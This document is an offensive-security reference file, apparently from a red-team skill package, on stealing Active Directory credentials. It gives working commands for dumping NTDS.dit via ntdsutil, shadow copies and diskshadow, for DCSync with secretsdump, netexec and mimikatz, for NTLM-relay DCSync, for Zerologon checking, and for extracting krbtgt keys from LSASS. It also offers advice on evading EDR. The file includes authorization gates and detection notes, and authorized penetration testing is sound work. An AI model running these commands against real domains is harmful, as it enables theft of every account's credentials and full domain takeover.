# AD Credential Access — NTDS.dit, DCSync & Legacy Checks

## Directory database extraction

### NTDS.dit dumping

Requires `ntds.dit` (default `%SystemRoot%\NTDS\ntds.dit`; confirm actual
path via `reg query HKLM\SYSTEM\CurrentControlSet\Services\NTDS\Parameters
/v "DSA Database file"`) plus the `SYSTEM` hive to decrypt it — it can't be
copied directly while in use, so exfiltration needs one of:

```powershell
# NTDSUtil (built-in, generates a clean IFM snapshot)
ntdsutil "activate instance ntds" "ifm" "create full C:\Windows\Temp\NTDS" quit quit

# Volume Shadow Copy
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit C:\ShadowCopy
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\ShadowCopy
vssadmin delete shadows /shadow=<id>          # clean up after exfil

# DiskShadow (VSS via a scriptable interface, evades some IFM/vssadmin-specific detections)
diskshadow.exe
> set context persistent nowriters
> add volume C: alias cdrive
> create
> expose %cdrive% E:
robocopy /B E:\Windows\NTDS .\ntds ntds.dit
```

For opsec, prefer forensic-tool workflows (FTK Imager raw disk read, `dumpit`/volatility for the
SYSTEM hive) over ad-hoc scripts — they trip fewer EDR signatures than NTDS-dumping utilities.

```bash
secretsdump.py -system SYSTEM -ntds ntds.dit LOCAL
gosecretsdump -ntds ntds.dit.save -system system.save   # faster on large files
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM    # full directory parse, not just secrets — not in the image: operator-provisioned
```

AD LDS instances keep a parallel `adamntds.dit`
(`C:\Program Files\Microsoft ADAM\instance1\data\adamntds.dit`) — same VSS
exfiltration approach, parsed with `ntdissector` (not in the image: operator-provisioned).

### DCSync

Abuses the DC replication API (`DsGetNCChanges` over DRSUAPI) to pull
credential material *as if* the requester were a peer DC — no direct file
access needed, and it's remote. Requires `DS-Replication-Get-Changes` +
`DS-Replication-Get-Changes-All` (held by Domain Admins/Enterprise Admins/
Administrators/DC computer accounts by default, but delegable — see
`references/credential-access-acl-spray.md` § ACL/ACE abuse for credential control).

```bash
secretsdump.py -just-dc -dc-ip <DC_IP> DOMAIN/user:password@dc.domain.local
secretsdump.py -hashes :<NThash> -just-dc DOMAIN/user@dc.domain.local

netexec smb 10.10.10.10 -u username -p password --ntds
netexec smb 10.10.10.10 -u username -p password --ntds vss   # VSS module
```
```
mimikatz# lsadump::dcsync /domain:htb.local /user:krbtgt
mimikatz# lsadump::dcsync /domain:htb.local /all /csv
```

**OPSEC note**: replication is normally DC-to-DC — a DCSync issued from a
user account is a strong, narrowly-scoped detection signal (Windows Event
4662 with the replication GUIDs, from a non-DC source). If the target is
vulnerable to Zerologon-class netlogon issues, DCSync can also be reached
via NTLM relay without prior credentials at all
(`ntlmrelayx.py -t dcsync://<DC_HOST> <RECEIVER>`, receiver: `references/relay-lateral-movement.md` § Listener Ports) — treat this path as maximally
loud and destructive; confirm authorization explicitly before use.

### Bounded legacy check: Zerologon (CVE-2020-1472)

Legacy-only, and bounded to a *check* unless explicitly authorized: exploitation sets
a DC's machine-account password to empty, breaking its secure channel (the machine
needs a rejoin/reset afterwards) — that is a `destructive` gate plus tier-0 sign-off,
never a routine step.

1. **Patch/enforcement level first** — decides everything. The fix shipped in the August 11, 2020
   cumulative updates; enforcement (`FullSecureChannelProtection`) rolled out from February 9,
   2021. Check the DC's installed
   KBs (`Get-HotFix`) and `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters`
   (`RequireSignOrSeal`, `FullSecureChannelProtection`). Patched/enforced ⇒ dead; don't spend time.
2. **Safe, non-destructive vulnerability check** (does not touch the secure channel):
   `nxc smb <DC> -u '' -p '' -M zerologon` reports whether the DC accepts the
   vulnerable netlogon sequence. The standalone check:
   `/opt/tools/zerologon/venv/bin/python3 /opt/tools/zerologon/zerologon-scan/zerologon_tester.py <DC_NETBIOS> <DC_IP>`.
3. Exploitation, only if ever authorized, then hands straight to DCSync with the
   recovered machine-account secret (`secretsdump.py -just-dc …`); the relay-only
   variant (`ntlmrelayx.py -t dcsync://<DC_HOST> <RECEIVER>`, above) needs no prior
   credentials but is maximally loud.

### Reversible encryption & in-memory extraction

Accounts with `UF_ENCRYPTED_TEXT_PASSWORD_ALLOWED`
(`userAccountControl` bit `0x80`) store a SYSKEY-decryptable, effectively
plaintext password:

```powershell
Get-ADUser -Filter 'userAccountControl -band 128' -Properties userAccountControl
```
Both `secretsdump.py` and mimikatz surface these automatically as
`CLEARTEXT` during NTDS/DCSync parsing.

On a live DC with SYSTEM/debug privilege, LSASS memory also holds live
Kerberos keys:
```
mimikatz> privilege::debug
mimikatz> sekurlsa::krbtgt
mimikatz> lsadump::lsa /inject /name:krbtgt
```
